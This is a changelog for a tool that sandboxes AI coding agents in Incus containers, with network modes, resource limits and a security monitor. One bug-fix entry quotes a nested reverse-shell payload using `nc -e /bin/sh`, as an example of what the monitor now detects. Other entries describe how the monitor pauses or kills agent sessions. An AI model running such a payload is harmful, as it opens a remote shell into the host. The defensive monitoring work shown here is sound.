- [Change] **`coi monitor` lists the threats the session monitor logged** — text output now shows, under the live rows, up to 10 threats the session's monitoring daemon logged for the container in the last 24 hours, newest first: time with date, level, title, category, description and, for a sensitive-file threat, the file and the process fields the record carries. A threat both live and logged is one row showing the action the daemon took. JSON output is unchanged; `coi audit` prints the whole audit log. Threat fields and process command lines are printed on one line, shortened.
- [Change] **Where to find OpenCode v1 sessions that `opencode2` took over on 0.16** — if you ran `opencode2` on coi 0.16 in a workspace that already had OpenCode v1 sessions from coi 0.15 or older, `opencode` may start without them: they are in `~/.coi/tool-data/opencode2/<hash>/share`. To get them back, close every session on that workspace and copy the whole directory to `~/.coi/tool-data/opencode/<hash>/share` (same `<hash>`). If the target already exists, move it aside first: it may hold newer `opencode` sessions, and the two directories can't be merged.
- [Change] **`coi clean` removes lock files of containers that no longer exist** — `~/.coi/locks` keeps one launch lock per workspace identity and one cleanup lock per slot-named container ever cleaned up, so a host that creates a new container per session grows one file per session forever. The default clean step now removes the locks whose container is gone from every Incus project; a lock held by a launch or cleanup in progress is kept, and `--dry-run` only counts.
- [Change] **Slot lookup asks Incus only for this identity's instances** — finding a free or reusable slot listed every instance on the host and kept this workspace's names in Go; the `incus list` call now carries a name filter, so containers of other workspaces no longer slow it down.
- [Change] **Faster container start** — `coi run` checks Incus availability and version side by side, and in restricted and allowlist network modes `coi shell` and `coi run` create a new container with its eth0 anti-spoofing keys and IPv6 settings in the same Incus call.

## 0.20.0 (2026-12-14)

### Features

- [Feature] **`coi shell --no-tool` sets up the container as usual and runs bash instead of the AI tool (#1335)** — so a script can run its own command in a fully prepared container, e.g. `coi shell --background --no-tool` and then `coi tmux send`. The same as `--debug`, which stays.
- [Feature] **`[container] delete_protection` keeps a persistent container from deletion (#1294)** — `coi kill` and `coi shutdown` stop it and keep it, `coi clean` skips it, `coi container delete` and `incus delete` refuse it. It implies `persistent`. `coi container protect` / `unprotect` toggle it on an existing container; `coi list` marks protected ones.
- [Feature] **`install-macos.sh` installs Coi on a Mac in one command (#1267)** — it sets up Lima and a `coi` VM, installs Coi and builds the image inside it, and adds a `coi` command on the Mac that runs Coi in the VM from the current folder. It checks free disk space, logs to `~/Library/Logs/coi-install-macos.log`, and has `status` and `uninstall`; running it again updates Coi. `COI_VM_*` variables size the VM.
- [Feature] **A tool declared in `tool.toml` can set `skills_dir`, `memory_paths`, `[[data_dirs]]`, `session_excluded_files` and `sqlite_wal_files` (#1315)** — the same per-tool settings the built-in tools have: where skills go, what `memory = "fresh"` removes, host-backed data dirs under `~/.coi/tool-data/<tool>/`, files kept out of a saved session, and SQLite WAL files cleaned on resume.
- [Feature] **Release assets have GitHub build provenance attestations (#1292)** — check a download with `gh attestation verify <file> --repo coipond/coi --signer-workflow coipond/coi/.github/workflows/release.yml`.

### Breaking

- [Breaking] **`coi build` builds `coi-default` from the profile applied over `~/.coi/config.toml`, and `--all` builds it once (#1317)** — a profile without its own `[container.build]` now inherits the top-level build settings. `coi build --all` ignores `--profile`, builds `coi-default` once from `[defaults] profile` (or the top-level config) and each custom alias once, warning when two profiles set different builds for one alias.
- [Breaking] **Forwarded sockets count as private data in the `coi shell` grants report (#1319)** — a forwarded SSH agent or `[[sockets]]` entry with public egress now gives a `Risk` row and a `sockets` `exfiltration_risk` item.
- [Breaking] **`coi run` warns about untrusted project config in one line per item (#1274)** — the same warnings as `coi shell`, instead of a four-line block or a count. Scripts that match the old texts must match the new ones.
- [Breaking] **The network monitor checks a logged packet once, not once per log line (#1312)** — a forwarded DNS query counted 2 or 3 times toward `dns_query_threshold` and could write duplicate threats. A threshold raised to allow for that can be lowered.
- [Breaking] **Without `$HOME`, user config, profiles, aliases and lock manifests are in the per-user directory (#1316)** — `$XDG_RUNTIME_DIR/coi` or `/tmp/coi-<uid>` (mode `0700`), not `/tmp/.coi`, which any user could create. Move your files from `/tmp/.coi`; paths locked under `/tmp/.coi/immutable-locks` need `sudo chattr -R -i`.
- [Breaking] **`coi container exists` and `coi container running` exit 3 when the Incus check fails (#1318)** — 1 now always means "no".
- [Breaking] **`opencode2 upgrade` refuses OpenCode versions before 2.2.0 (#1320)** — it installs from GitHub releases, which start at 2.2.0, and exits 2 for older versions.
- [Breaking] **`coi shell --background` refuses an environment variable name that is not a shell name (#1297)** — as an attached `coi shell` does; rename e.g. `MY-VAR` to `MY_VAR`.
- [Breaking] **`[monitoring] audit_log_retention_days` prunes the audit log (#1285)** — entries older than N days (default 30) are removed by the monitor and `coi clean`; `0` keeps everything. Before, the key was ignored and the logs grew forever.
- [Breaking] **`coi list --format json` uses snake_case keys for saved sessions (#1303)** — `id`, `saved_at` and `workspace` instead of `ID`, `SavedAt` and `Workspace`.

### Changed

- [Change] **In a Lima or Colima VM, `install.sh` makes a btrfs storage pool instead of ZFS (#1267)** — ZFS's cache can take up to half of a small VM's memory.

### Bug Fixes

- [Bug Fix] **The image verifies the OpenCode v2 download (#1320)** — its sha256 digest and GitHub attestation are checked. Takes effect on the next `coi build`.
- [Bug Fix] **`install.sh` downloads the release binary when GitHub's API rate-limits the caller (#1267)** — it used to fall back to a source build, which needs Go.
- [Bug Fix] **`coi health` in a Lima VM on a Mac reports the Mac's free disk space (#1267)** — not the VM's sparse disk. The OS line says `[lima]` or `[colima]`.
- [Bug Fix] **A session save or tool data copy stops at 500,000 entries (#1314)** — also on the file-pull fallback; the previous saved copy is kept.
- [Bug Fix] **The network monitor checks sockets of a network namespace no thread is in (#1295)**.
- [Bug Fix] **A reverse shell in a quoted nested shell payload is detected (#1299)** — e.g. `bash -c "sh -c 'nc -e /bin/sh host 4444'"`, without flagging `ruby -E UTF-8`.
- [Bug Fix] **Container environment values stay off the host `incus` command line (#1298)** — they go to Incus over stdin.
- [Bug Fix] **The kernel version check reads Debian and Raspberry Pi OS kernels (#1291)** — releases like `6.12.38+deb13-amd64`.
- [Bug Fix] **The image's Docker socket group follows `CODE_USER` (#1289)**.
- [Bug Fix] **`coi health` reads storage pool sizes given in PiB (#1290)**.
- [Bug Fix] **An alias conflict found after `coi shell` setup no longer leaves the container behind (#1310)**.
- [Bug Fix] **Runtime `coi hosts` entries are cleared at the next session setup (#1288)**.

## 0.19.0 (2026-12-10)

### Features

- [Feature] **`[limits.runtime] restart_on_max_duration` restarts an attached `coi shell` stopped at `max_duration` (#1275, #1280)** — the session comes back with `--resume`: a persistent container is started again, an ephemeral one is replaced on the same slot, and the limit counts from the new start. A session with no conversation yet (Claude, Codex) starts a new session instead. The stop ends every process left in the container. Default `false`; not applied to `coi shell --background` or `coi run`.
- [Feature] **`[limits.runtime] stop_idle_wait` holds the `max_duration` stop while you type (#1278)** — e.g. `"30s"`: the container is stopped only after its tmux session had no key or mouse input for that long, at the latest after `stop_idle_max_wait` (default `"15m"`). Only input counts, and a session nobody is attached to stops at once. Default `"0"`; `coi shell` only.
- [Feature] **`[tool] skills` installs skill folders into the selected tool (#1270)** — host folders with a `SKILL.md` are copied read-only into the tool's skills directory at every `coi shell` and `coi run --prompt`, so a profile that switches tool needs no per-tool mount. Ignored in project config and profiles; skipped with a warning when a mount overlaps the skills directory.
- [Feature] **A tool can be declared in `~/.coi/tools/<name>/tool.toml`, without Go code (#1269)** — `[tool] name = "<name>"` selects it. The file sets the binary, launch/resume/continue arguments, config files to copy, sandbox settings, context file, `[env]` and how to find the session to resume; a declared tool gets the same git identity, credentials and session save as a built-in. Install its binary with `[container.build]` or `[tool] pre_launch`. A built-in name always selects the built-in.
- [Feature] **`coi freeze [container-name]` freezes a running container (#1217)** — its processes stop and keep their memory; `coi unfreeze` resumes it. Without a name it picks the workspace's running container.
- [Feature] **`coi df` shows the disk space of coi containers, images and saved sessions (#1219)** — and how much `coi clean` can reclaim. `--verbose` lists each item, `--json` prints JSON.
- [Feature] **`[clean] stopped_older_than` keeps recently used stopped containers (#1216)** — e.g. `"7d"`: `coi clean` deletes only stopped containers last used before that. Ignored in project config.
- [Feature] **`[network] mode = "learn"` suggests an `allowed_domains` list (#1203)** — it runs like `open` mode and, when the session ends, prints the public hosts the container connected to as an `allowed_domains = [...]` block for an `allowlist` profile (`coi shell` also saves it under `~/.coi/logs`). Review it before use. A project config cannot set it.
- [Feature] **`coi container exec --env NAME` passes coi's own value of `NAME` (#1268)** — so a caller can keep a secret off coi's command line.
- [Feature] **The `coi shell` grants report names the exfiltration risk (#1261)** — when the agent holds private data (tool config, `[[credentials]]`, extra mounts, forwarded variables) and the network mode allows public egress, a `Risk` row lists them and how to remove one. `coi shell --json` has `exfiltration_risk`.
- [Feature] **The audit log records coi's policy decisions, with the reason (#1197)** — each mount, socket, credential, port or setting coi drops or refuses, each protected path and the network policy, as `category` `policy` records in `~/.coi/audit/<container>.jsonl`.
- [Feature] **A saved session records what produced it (#1264)** — `coi_version`, `tool`, `image_alias` and `image_fingerprint` in `metadata.json`, shown by `coi list --all --format json`.
- [Feature] **`install.sh` verifies the downloaded binary against `checksums.txt` (#1202)** — it stops on a mismatch or a missing checksum.
- [Feature] **`coi shell` and `coi run` note when security monitoring is off in `restricted` or `allowlist` mode (#1199)**.

### Breaking

- [Breaking] **Usage errors exit 2 (#1221, #1272, #1273)** — a wrong number of arguments, an extra positional argument (now rejected by every command instead of ignored), an unknown flag, an unknown command and a mistyped subcommand (which printed help and exited 0) all exit 2. A flag value of the wrong type still exits 1. `coi kill`, `coi persist` and `coi shutdown` still take any number of names.
- [Breaking] **Environment values are no longer on the host `incus` command line (#1268)** — `coi shell`, `coi run` and `coi container exec` passed them as `--env KEY=VALUE`, readable by any host user with `ps`; they now go over stdin or a private temp file. A variable name that is not a shell name (e.g. `MY-VAR`) now fails, and an exec with variables needs `sh` in the image.
- [Breaking] **Default CPU, memory and process limits (#1224)** — the default profile sets `[limits.cpu] allowance = "50%"`, `[limits.memory] limit = "80%"` (soft) and `[limits.runtime] max_processes = 10000`. A persistent container gets them on its next `coi shell` or `coi run`. `"100%"`, `"100%"` and `0` lift them.
- [Breaking] **`coi clean` keeps stopped persistent containers (#1237)** — also with `--force`, `--all` and `--pools`; add `--include-persistent` to delete them.
- [Breaking] **`auto_kill_on_critical` pauses a persistent container instead of deleting it (#1222)** — `coi list` shows `Reason: monitor:<threat>`; then `coi unfreeze` or `coi kill` it. Non-persistent containers are still deleted.
- [Breaking] **`open` mode fails to start when it cannot block the cloud metadata endpoint (#1201)** — `coi shell`, `coi run`, `coi container start` and `coi container launch` ran with 169.254.0.0/16 reachable when nft was unusable. Fix nft (`coi health --fix`) or set `block_metadata_endpoint = false`.
- [Breaking] **`coi container launch` and `coi container start` set eth0 anti-spoofing on coi containers (#1250)** — as `coi shell` does; in `restricted` and `allowlist` mode they fail when it cannot be set. An `open`-mode container they launch no longer reaches siblings on the bridge.
- [Breaking] **`coi run` exits 124 when `max_duration` stops the container (#1236, #1263)** — as `timeout(1)`, and says so on stderr (`Command stopped: max_duration reached`, plus `[limits]` lines).
- [Breaking] **Host tool configs that run without a prompt are read-only in the container when present (#1200)** — pre-commit, lefthook, `.mcp.json`, Gemini, Cursor hooks, `.idea/`, dev container, npm, yarn, pnpm, irb, pry and mise files. Edit them on the host, or opt out with `writable_paths`.
- [Breaking] **The monitor flags writes to tool credential files in root's home (#1207)** — HIGH, pauses the session, as in the code user's home; a `sudo <tool> login` now pauses too.
- [Breaking] **`coi monitor` checks connections with the session's `[network]` and `[monitoring]` settings (#1242)** — not the current directory's, so it flags and permits what the session monitor does.
- [Breaking] **A persistent container does not start when a `[[mounts]]` source now resolves elsewhere (#1218)** — point the path back or re-create the container.
- [Breaking] **A project profile cannot use a built-in profile's name (#1211)**, **and `context` in a project profile is ignored (#1214)** — rename the profile; put `context` in a profile under `~/.coi/profiles`.
- [Breaking] **`coi container exec --capture` reports the command's real stderr; the error moved to a new `error` field (#1215)**.
- [Breaking] **The audit log holds policy records, also without monitoring (#1197)** — filter threat events with `.category != "policy"`.
- [Breaking] **`coi tool spec` gives claude the system prompt as `--append-system-prompt-file <file>` (#1247)** — `--append-system-prompt "$(cat …)"` failed at 128 KiB.
- [Breaking] **A config load error prints only the error, without the usage text (#1251)**.

### Changed

- [Change] **Faster session start (#1228, #1252, #1265)** — a new container's devices are added in one Incus update, drifted limits are set in one call, and a saved config dir is restored in one push.
- [Change] **Protected paths are counted at startup instead of listed (#1225)** — `coi shell --json` still lists them.
- [Change] **The sandbox context keeps per-session values in a last `# This Session` section (#1226)** — so the text before it stays the same and the tool's prompt cache keeps it.
- [Change] **User-added protected paths with `.` or `-` get a hashed Incus device name (#1213)** — so two paths can no longer map to one device; a persistent container renames them on its next start.
- [Change] **Without `$HOME`, the network cache is in a per-user directory (#1205)** — `$XDG_RUNTIME_DIR/coi` or `/tmp/coi-<uid>`, mode `0700`.
- [Change] **Incus 7.6 is recommended, and coi warns on older Incus (#1208)** — the minimum stays 6.1.

### Bug Fixes

- [Bug Fix] **A mount under a tool's config dir no longer leaves the session logged out (#1232, #1233)** — a `[[mounts]]` entry under `~/.claude` (e.g. `skills`) or at `~/.claude.json` stopped 0.18.0 from copying in `.credentials.json`, `settings.json`, `CLAUDE.md` and `.claude.json`. Ownership fixes now skip mount points and only warn.
- [Bug Fix] **Containers on the same bridge cannot reach each other past the firewall (#1239, #1243)** — a restricted or allowlist container and one coi did not create could talk directly, and any coi container could send into a sibling by routing via the gateway. coi now drops both.
- [Bug Fix] **The monitor no longer kills the container for reverse-shell text in another program's arguments (#1231, #1260, #1279)** — a `grep "bash -i"`, a commit message, a here-document, a comment or `ruby -E UTF-8` was CRITICAL. Real reverse shells still are.
- [Bug Fix] **The security monitor pauses again after `coi unfreeze` (#1217)**.
- [Bug Fix] **The NFT network monitor no longer flags firewall-allowed LAN traffic at session start (#1240)**.
- [Bug Fix] **The network monitor reads the network namespace of every thread (#1210)**.
- [Bug Fix] **A failed or interrupted `coi shell` setup no longer leaves the container behind (#1220, #1254)** — a container the launch created is removed, a persistent or restarted one is stopped, and immutable flags are cleared.
- [Bug Fix] **`coi shell` saves a stopped leftover container's session before removing it (#1204)**.
- [Bug Fix] **`--resume` picks the newer of two sessions saved in the same second (#1235, #1266)**.
- [Bug Fix] **`--resume`, `coi audit --follow` and restricted/allowlist sessions work for host UIDs above 65535 (#1227)**.
- [Bug Fix] **Session saves stop when the container stops sending data (#1206), and pulls stop at 8 GiB (#1249)** — instead of hanging or filling the host disk.
- [Bug Fix] **Environment values reach the tmux session without appearing on any command line (#1223)**.
- [Bug Fix] **Restarting a stopped container reports protected paths only after Incus added them (#1253)**.
- [Bug Fix] **`coi shell` suggests `coi container stop`, not `coi shutdown`, to restart or stop a persistent container (#1244)** — `coi shutdown` deletes it.

## 0.18.0 (2026-12-04)

### Features

- [Feature] **tmux settings live in `[shell.tmux]`, and right-click no longer opens tmux's menu (#1186)** — a right-click goes to the program in the pane, Shift+right-click reaches the terminal's menu, and the wheel still scrolls. Set `right_click_menu = true` to keep tmux's menu; in a persistent container it comes back after the tmux server restarts.
- [Feature] **`coi shell` and `coi run` warn when a reused persistent container runs an outdated image (#1173)** — after `coi build --force`, coi says to recreate the container. `coi list` shows `Image outdated:` and `coi list --json` an `image_outdated` field.
- [Feature] **`coi list` shows why coi stopped or froze a container (#1174)** — a `Reason:` line (`monitor:<threat>`, `max_duration` or `user`), and `state_reason` / `state_reason_at` in `--json`.
- [Feature] **`[container] keep_on_failed_save` (#1134)** — keeps a non-persistent container whose session save failed, so the conversation can be saved later with `coi shell --resume=<id>`.
- [Feature] **The sandbox context says when `[tool] memory = "fresh"` reset the tool's memory (#1168)** — so the agent knows what earlier sessions installed is still there.

### Breaking

- [Breaking] **Config files refuse unknown keys (#1186)** — `~/.coi/config.toml`, `$COI_CONFIG` and a project `.coi/config.toml` fail to load and name each unknown key, as profiles already did. Removed sections fail too: delete `[network.logging]`.
- [Breaking] **`[shell] use_tmux` is now `[shell.tmux] enabled` (#1186)** — rename the key; the old one fails to load.
- [Breaking] **Removed config-shaped flags fail as plain unknown flags (#1186)** — `--tmux`, `--tool`, `--image`, `--persistent`, `coi build --compression` and `coi shutdown --timeout` no longer print a migration hint.
- [Breaking] **`coi list` rejects positional arguments (#1180)** — `coi list foo` exits 2 instead of ignoring `foo`. Filter with `--running`, `--stopped` or `--status`.
- [Breaking] **`restricted` and `allowlist` modes need NIC anti-spoofing on `eth0`, also on a reused persistent container (#1167)** — coi sets the missing keys on restart and refuses to start when it cannot. `open` mode still only warns.
- [Breaking] **A connection attempt the firewall rejects is a WARNING, not a HIGH threat (#995, #1169, #1183)** — it no longer pauses the container. Attempts to `[monitoring] rejected_burst_threshold` (default 10) destinations within `rejected_burst_window_sec` (default 60) are HIGH. `coi monitor` rates them the same way.
- [Breaking] **The security monitor flags writes to the code user's persistence and credential files (#1157)** — `~/.ssh/authorized_keys`, `~/.bashrc`, `~/.profile`, the user crontab and copied-in tool credential files. A write is HIGH and pauses the session; run `coi unfreeze` to continue.

### Changed

- [Change] **The `hardened` profile uses `allowlist` network mode (#1166)** — with a default host list; `coi profile info hardened` shows it.
- [Change] **Faster session start (#1162, #1187)** — tool config is set up in one exec and one push per file, and a reused container's device changes are applied in one Incus update.

### Bug Fixes

- [Bug Fix] **Claude Code's "Autocompact now defaults to 400k tokens" dialog no longer blocks every new container (#1185)** — coi marks it as seen in the copied `~/.claude.json`, as pressing Esc would.
- [Bug Fix] **`coi run --prompt` and `coi tool spec` pass prompts starting with `-` and prompts of 128 KiB or more (#1181, #1188)** — the prompt goes to claude on stdin (to codex after `--`).
- [Bug Fix] **`coi validate profile` names the unknown key in a nested section (#1186)** — instead of only `/network: validation failed`.
- [Bug Fix] **`coi shell` refusals for a running container suggest `coi container stop` (#1184)** — not `coi shutdown`, which also deletes a persistent container.
- [Bug Fix] **`opencode2 upgrade` works (#964, #1179)** — OpenCode v2 is installed with mise.
- [Bug Fix] **`/tmp` files are no longer removed after one hour unused (#1172)** — `[limits.disk] tmp_max_age` (default `"7d"`) and `tmp_max_size` (default `"4GiB"`, least recently used first) replace it; `"0"` turns a limit off. The size limit takes effect after `coi build --force`.
- [Bug Fix] **Session start fails when a protected path cannot be protected (#1165)** — instead of continuing without it.
- [Bug Fix] **Session save no longer hangs on FIFOs and sockets in the tool config directory (#1145)**.
- [Bug Fix] **`coi shell --resume` saves a stopped session container before removing it (#1133, #1161)** — so the session's latest turns are kept after a host reboot or a killed coi.
- [Bug Fix] **`coi update patterns` updates existing GTFOBins and Sigma databases (#1159)**.
- [Bug Fix] **The security monitor checks connections in nested network namespaces (#1164)** — e.g. from a Docker container inside the session.
- [Bug Fix] **The security monitor no longer flags firewall-allowed LAN traffic at session start (#1189)** — its first poll waits for the firewall rules.
- [Bug Fix] **The security monitor no longer flags a service on a port you permitted (#1139)** — an explicit `host:port` permit skips the suspicious-port check.
- [Bug Fix] **The security monitor finds the right container in a non-default Incus project (#1157)**.
- [Bug Fix] **Sensitive-file monitoring detects access when coi runs as root or with the needed capabilities (#1153)**.
- [Bug Fix] **IPv6 and boot-time egress are dropped at the container's veth (#1136)** — so `restricted` and `allowlist` modes also hold on bridged networks.
- [Bug Fix] **omp keeps its sessions in the workspace and gets the sandbox context and your credentials (#1142)**.
- [Bug Fix] **`coi profile info` prints every `[container]` key it detects (#1177)**.
- [Bug Fix] **`coi exec --capture` keeps the command's exit code (#1178)** — an Incus error no longer collapses it to 1 or prefixes the JSON stderr.

## 0.17.0 (2026-11-25)

### Features

- [Feature] **goose support (#978, #982, #1049, #1083, #1085)** — add `"goose"` to `[container.build] agents` and set `[tool] name = "goose"`. coi brings in your goose config and credentials, keeps sessions per workspace, supports `--resume`, `permission_mode` and `coi run --prompt`. Fixes #970.
- [Feature] **`[tool] memory = "fresh"` (#1124)** — a persistent container starts each new session without the tool's earlier conversation history and memory; packages, files and settings stay. `--resume` still brings back the resumed session. Fixes #1096.
- [Feature] **`coi shell --json` (#1086)** — prints the startup access summary as JSON.
- [Feature] **The security monitor detects more reverse shells (#1156)** — a shell whose input or output is a network connection is flagged as critical.

### Breaking

- [Breaking] **`open` mode blocks the cloud metadata endpoint (#1143)** — set `block_metadata_endpoint = false` to reach it.
- [Breaking] **`restricted` and `allowlist` modes block Tailscale and CGNAT addresses (#1135)** — `100.64.0.0/10` is treated as a private network. To reach a peer, use `[[network.hosts]]` or `allow_local_network_access = true`.
- [Breaking] **The security monitor flags LAN connections in `restricted` mode (#1081)** — as it already did in `allowlist` mode. Destinations the firewall allows are not flagged.
- [Breaking] **LAN traffic in `open` mode is no longer flagged (#1006)** — use `restricted` or `allowlist` mode to have it detected.
- [Breaking] **Persistent containers are reused when config doesn't say otherwise (#1146)** — a container made persistent (e.g. with `coi persist`) is restarted and kept instead of being replaced. Set `[container] persistent = false` for the old behaviour.
- [Breaking] **I/O alerts count workspace I/O where possible (#1140)** — installing packages or pulling images no longer counts as a large workspace read. Where coi can't tell the two apart, the alert says "container I/O".
- [Breaking] **`coi build` uses Ubuntu 26.04 LTS (#972, #1109)** — existing images keep their base until rebuilt. To stay on 24.04, set `[container.build] base = "ubuntu:24.04"`.
- [Breaking] **The image no longer includes snapd (#1047)** — it caused monitor alerts at startup. Takes effect after `coi build --force`.
- [Breaking] **Restarting a persistent container applies the current `[limits]` (#974)** — limits set by hand with `incus config` are replaced; move them into `[limits]`.
- [Breaking] **`coi kill`, `coi shutdown` and `coi attach` reject ambiguous arguments (#1038, #1061, #1048)** — e.g. `--slot` or `--all <name>`, which used to be ignored or act on every container. To target a slot, use `<alias>-<N>` or the container name.
- [Breaking] **An alias ending in `-<N>` means the alias (#979)** — `app-2` is no longer read as slot 2 of `app` when an alias with that full name exists.
- [Breaking] **`coi run` passes everything after the command to the command (#968)** — put coi flags before the command.
- [Breaking] **`coi clean --orphans` only removes network interfaces coi created (#1067)** — remove older leftovers with `sudo ip link delete <veth>`.
- [Breaking] **`coi file pull` refuses symlinks on every Incus version (#1025)** — pull the target path instead.
- [Breaking] **An invalid `[ports]` section in a config file is an error (#1093, #1026)** — config files get the same checks as profiles.

### Changed

- [Change] **The `hardened` profile runs without sudo (#1138)** — the agent can't become root. New setting: `[security] passwordless_sudo` (default `true`).
- [Change] **`restricted` and `allowlist` modes block services on the host (#981)** — allow one with `[[network.hosts]]` or `allowed_domains`, or all with `[network] allow_host_access = true`.
- [Change] **Warning for private `allowed_domains` addresses that allowlist mode blocks (#1089)**
- [Change] **Faster commands on busy hosts (#999, #1000, #1001, #1003, #1004, #1007, #1020)** — with many containers, sessions, profiles or large allowlists.
- [Change] **A broken profile only fails commands that use it (#1003)**
- [Change] **Clear message when the configured tool is not installed (#986)**
- [Change] **`coi build` no longer connects to SSH port 22 (#1022)**
- [Change] **`coi shell <alias>` warns when `-w` is ignored (#1078)**
- [Change] **`strip_attribution` also covers pull requests (#973)**
- [Change] **Smaller sandbox context file (#941)** — it uses less of the agent's context window.
- [Change] **Incus 7.5 is the recommended version (#953)** — the minimum stays 6.1.
- [Change] **`[network.logging]` is removed (#961)** — it never did anything; configs that set it still load, with a warning.
- [Change] **`coi image list` hints are up to date (#950)**

### Bug Fixes

- [Bug Fix] **`block_metadata_endpoint` works in allowlist mode with local network access on (#1143)**
- [Bug Fix] **`coi persist` keeps the container (#1146)** — it is no longer deleted at the end of the session.
- [Bug Fix] **An interrupted session save no longer loses the saved session (#1132)**
- [Bug Fix] **A reused persistent container drops socket forwards that config no longer asks for (#1137)**
- [Bug Fix] **A session that ends while Incus is unreachable is left intact (#1131)** — coi no longer reports it as removed.
- [Bug Fix] **The security monitor keeps running when Incus or the container hangs (#1080, #1056)**
- [Bug Fix] **auth.log and syslog monitoring no longer stops at random (#1055)**
- [Bug Fix] **The security monitor no longer pauses containers for harmless traffic (#1041, #1005, #972)** — nested Docker, DNS lookups in allowlist mode, and systemd-resolved. Fixes #995.
- [Bug Fix] **Long-lived allowlisted connections no longer pause the container (#1044)**
- [Bug Fix] **Blocked DNS lookups in allowlist mode fail at once (#972)**
- [Bug Fix] **More git files are protected from the container (#945, #954, #1063, #1071, #1079, #1084, #1097, #1098, #1099, #1113, #1117)** — submodule and nested repositories, linked worktrees, `commondir`, and paths with special characters.
- [Bug Fix] **A slow `poweroff` no longer leaves an ephemeral container running (#1054)**
- [Bug Fix] **Containers from OCI registry images work with network rules and host entries (#1047)** — fixes #977.
- [Bug Fix] **OpenCode no longer asks for confirmation in bypass mode (#1046)** — fixes #1045.
- [Bug Fix] **opencode2 fixes (#937, #947, #956, #959)** — uses your v2 settings, keeps its own history and plan files, and leaves no background server running.
- [Bug Fix] **Files keep their owners on newer Incus versions (#962, #1052, #1116)** — for `coi file push` and the files coi copies in.
- [Bug Fix] **Files and dirs coi creates in the container belong to the code user (#1106, #1120)**
- [Bug Fix] **The container hostname resolves from the start (#1060)** — takes effect after `coi build --force`.
- [Bug Fix] **The mouse wheel scrolls `coi shell` history (#948, #969)** — takes effect after `coi build`. Fixes #930.
- [Bug Fix] **Image builds no longer hang on a slow apt mirror (#943)**
- [Bug Fix] **`coi build` and `coi health` work for host UIDs above 65535 (#1043)** — `coi build` no longer fails to push its build files, and `coi health` skips the secret masking check with a warning instead of failing it.
- [Bug Fix] **Image builds with pi no longer fail to find the installed pi binary (#1035)**
- [Bug Fix] **pnpm works in the image again (#967)** — rebuild with `coi build --force`.
- [Bug Fix] **Files written to `/tmp` at startup are kept (#955)**
- [Bug Fix] **Network fixes for containers on a non-default network (#1024, #1032)**
- [Bug Fix] **No false bridge forwarding warning (#1002)**
- [Bug Fix] **Session logs describe LAN access correctly (#1108, #1121)**
- [Bug Fix] **coi leaves other containers and their network interfaces alone (#997)**
- [Bug Fix] **Alias fixes (#957, #1076, #1123)** — aliases no longer remember `[defaults] profile`, work when they start with the container prefix, and reach frozen containers.
- [Bug Fix] **`coi list` and `coi top` show the right session, mode and workspace (#1070, #1125)**
- [Bug Fix] **`coi top` is fast again on Incus 7.5 (#966)**
- [Bug Fix] **`coi attach` ignores stopped containers (#1048)**
- [Bug Fix] **`coi shell --slot N` falls back to a lower free slot (#975)**
- [Bug Fix] **`coi shell --resume=<id> --continue` resumes `<id>` (#1078)**
- [Bug Fix] **`coi run` rejects `--resume` and `--continue` (#968)**
- [Bug Fix] **`coi file` fixes (#1051, #1077)** — relative container paths in `pull -r`, and a usage error instead of a crash for an empty path.
- [Bug Fix] **An explicit `max_processes = 0` overrides an earlier limit (#936)** — `0` (unlimited) in a later config or profile layer was ignored, so a limit from an earlier layer stayed.
- [Bug Fix] **Config fixes (#1033, #1126, #1128)** — a config file named twice loads once, an unknown `permission_mode` warns, and a bad workspace config exits 5.
- [Bug Fix] **`coi shell --resume` no longer prints a misleading persistent-mode message (#1019)**
- [Bug Fix] **Help and messages are accurate (#998, #1107, #1127)**

## 0.16.0 (2026-10-23)

### Features

- [Feature] **`coi shell` shows what the session can access (#901)** — at startup, one summary lists what the container can reach on the host: mounts, network, forwarded credentials and environment variables, Docker, and resource limits.
- [Feature] **`coi run --prompt` works with opencode (#904)** — headless prompts now run with opencode as well as claude.
- [Feature] **Agent skill for writing profiles (#900)** — `skills/coi-profile/SKILL.md` helps a coding agent write and check a coi profile.
- [Feature] **OpenCode v2 support (#924)** — `[tool] name = "opencode2"` runs OpenCode v2, which can be installed next to v1.

### Breaking

- [Breaking] **The image ships OpenCode v2 instead of v1 by default (#924)** — to keep using v1, add `"opencode"` to `[container.build] agents`. Takes effect on the next `coi build`.
- [Breaking] **The `default` and `hardened` profiles can't be deleted (#925)** — `coi profile delete` now refuses both names.
- [Breaking] **`coi file push -r` no longer merges into an existing directory (#914)** — it follows the same destination rules as `coi file pull` and won't overwrite an existing target.
- [Breaking] **Project config can't forward host secrets (#898)** — `forward_env` and `[ssh] forward_agent = true` in a repo's `.coi/` config are ignored. Set them in `~/.coi/config.toml` or a profile under `~/.coi/profiles/`.

### Changed

- [Change] **OpenCode v1 is kept on v1.x (#903)** — `coi build` no longer jumps to a new major version on its own.
- [Change] **Faster container removal and build progress (#902)** — removing containers is quicker, and `coi build` shows progress while it runs.

### Bug Fixes

- [Bug Fix] **Resumed sessions use the right profile (#939)** — `coi shell --resume` applies a single profile in the documented order instead of mixing two.
- [Bug Fix] **Resuming opencode reopens the same session (#905)**
- [Bug Fix] **Correct exit codes when Incus is unavailable (#910)** — `coi shell`, `coi run` and `coi build` exit 3, matching the docs.
- [Bug Fix] **`--slot` rejects negative numbers (#921)**
- [Bug Fix] **opencode data no longer fills up the workspace (#933)** — it is stored outside the project, and existing data is moved automatically. Fixes #929.
- [Bug Fix] **`coi audit --file --follow` stops on Ctrl+C (#934)**
- [Bug Fix] **Resume opens the latest Claude conversation (#932)** — it no longer picks an old or empty one.
- [Bug Fix] **`--profile default` works with config mounts (#928)**
- [Bug Fix] **`coi run` keeps an alias's saved profile (#927)**
- [Bug Fix] **`coi file push -r` respects the destination name (#914)**
- [Bug Fix] **`refresh_interval_minutes = 0` turns off allowlist refresh (#895)**
- [Bug Fix] **The README profile example works again (#890, #894)**
- [Bug Fix] **`coi audit` shows security monitor events (#897)**
- [Bug Fix] **Auto-pause and auto-kill settings apply to network threats (#896)**
- [Bug Fix] **`coi tool spec --help` describes `env` correctly (#906)**

## 0.15.0 (2026-10-12)

### Features

- [Feature] **Allowlist mode can reach a single LAN service (#887, #888)** — a `[[network.hosts]]` entry with a private IP and `ports` (e.g. `ports = [443]`) is reachable on just those ports, without `allow_local_network_access` opening the whole LAN. Ports 53 and 853 are refused. Security monitoring, in restricted and allowlist mode, no longer flags (or auto-pauses on) a connection the firewall deliberately allows to a LAN host: a `[[network.hosts]]` service, one added with `coi hosts add`, or a pinned LAN resolver. Other ports on that host are still flagged.

### Breaking

